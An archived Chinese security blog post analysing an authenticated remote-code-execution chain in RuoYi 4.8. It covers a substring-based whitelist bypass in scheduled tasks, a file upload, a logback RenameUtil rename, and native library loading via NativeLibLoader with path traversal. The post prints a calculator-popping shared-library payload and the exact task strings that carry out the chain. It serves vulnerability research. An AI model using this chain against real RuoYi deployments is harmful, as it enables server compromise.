---
title: ruoyi4.8后台RCE分析
author: aecous
blog_name: Prove yourself
blog_url: https://aecous.github.io/
source_url: https://aecous.github.io/2025/05/24/ruoyi4-8%E5%90%8E%E5%8F%B0RCE%E5%88%86%E6%9E%90
published_at: '2025-05-24'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 利用需要知道profile目录 <https://github.com/yangzongzhuan/RuoYi/releases> 导入数据库，修改application-druid中的数据库账号密码 修改application中的文件路径及log存放路径
  启动成功 根据提交数据包锁定后端路由 调试看一下具体做了什么...
license: 版权归原作者所有
content_hash: sha256:0f0e295b50388b7b50442e03d901b569c14097f94f66c985d4c4885fe21e9796
---

> **原文标题**：ruoyi4.8后台RCE分析
> **作者 / 博客**：aecous（[Prove yourself](https://aecous.github.io/)）
> **原文链接**：<https://aecous.github.io/2025/05/24/ruoyi4-8%E5%90%8E%E5%8F%B0RCE%E5%88%86%E6%9E%90>
> **发布日期**：2025-05-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

利用需要知道profile目录

### 环境搭建

<https://github.com/yangzongzhuan/RuoYi/releases>

导入数据库，修改application-druid中的数据库账号密码

修改application中的文件路径及log存放路径

![](./images/01.webp)

![](./images/02.webp)

启动成功

![](./images/03.webp)

### 漏洞分析

#### 计划任务

![](./images/04.webp)

根据提交数据包锁定后端路由

![](./images/05.webp)

![](./images/06.webp)

调试看一下具体做了什么

前几个都是在判断是否有包含rmi ldap http关键词,禁止对这些协议进行调用

![](./images/07.webp)

还判断了是否有一些黑名单中的类

![](./images/08.webp)

进入白名单的判断

![](./images/09.webp)

提取出调用的类名，判断其中是否包含白名单字符串

![](./images/10.webp)

白名单字符串为com.ruoyi.quartz.task

![](./images/11.webp)

注意这里是用正则去匹配的，所以该字符串在任意位置都可以，所以存在可以绕过的可能

![](./images/12.webp)

后续就会进入正常的保存计划任务流程

![](./images/13.webp)

当启动任务时，会调用方法

![](./images/14.webp)

获取需要调用的类名方法名参数值

![](./images/15.webp)

在获取方法参数时进行了处理，只允许为字符串/布尔/长整/浮点/整形，无法传递类对象

![](./images/16.webp)

接着会实例化该类，反射调用其方法

![](./images/17.webp)

该方法为public修饰

![](./images/18.webp)

我们想要利用需要达成的是

- 使用的类不在黑名单中
- 要存在com.ruoyi.quartz.task字符串
- 不可以使用rmi ldap http协议

#### 文件上传

而在ruoyi中存在一个文件上传点

![](./images/19.webp)

我们可以随便上传一个文件看看

![](./images/20.webp)

![](./images/21.webp)

那么我们可以上传一个名字包含com.ruoyi.quartz.task字符串的文件

![](./images/22.webp)

#### 结合导致RCE

在java中存在一种机制叫做JNI，可以通过加载外部链接库，从而执行其中的构造函数

而com.sun.glass.utils.NativeLibLoader的loadLibrary方法就可以去加载链接库，也是public修饰

![](./images/23.webp)

![](./images/24.webp)

![](./images/25.webp)

注意他会自动在后面添加dylib等后缀，在不同的系统中可能有不同的后缀，并且要注意架构问题

构造并上传链接库

```
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>

__attribute__ ((__constructor__)) void angel (void) {
    // 调用 system 函数打开计算器应用程序
    system("open -a calculator");
}

//gcc -arch x86_64 -shared -o 1.dylib calc.c
//根据不同架构修改
```

编译后上传该文件

![](./images/26.webp)

![](./images/27.webp)

我们还需要修改文件名，挖一个

```
import java

from Method m,MethodCall mc
where mc.getEnclosingStmt() = m.getBody().getAChild*() and
    (mc.getCallee().hasName("rename") or
    mc.getCallee().hasName("renameTo") or
    mc.getCallee().hasName("resolveSibling") or
    mc.getCallee().hasName("copy") or
    mc.getCallee().hasName("move"))
select m,m.getDeclaringType()
```

![](./images/28.webp)

![](./images/29.webp)

使用RenameUtil类方法去对文件名进行修改

```
ch.qos.logback.core.rolling.helper.RenameUtil.renameByCopying("/Users/Aecous/tmp/upload/2025/04/25/com.ruoyi.quartz.task_20250425182743A001.txt","/Users/Aecous/tmp/upload/2025/04/25/com.ruoyi.quartz.task_20250425182743A001.dylib");
```

可以修改指定文件名

![](./images/30.webp)

启动任务

![](./images/31.webp)

![](./images/32.webp)

文件名修改成功

尝试rce

```
com.sun.glass.utils.NativeLibLoader.loadLibrary('../../../../../../../../../../../Users/Aecous/tmp/upload/2025/04/25/com.ruoyi.quartz.task_20250425182743A001');
```

![](./images/33.webp)

![](./images/34.webp)
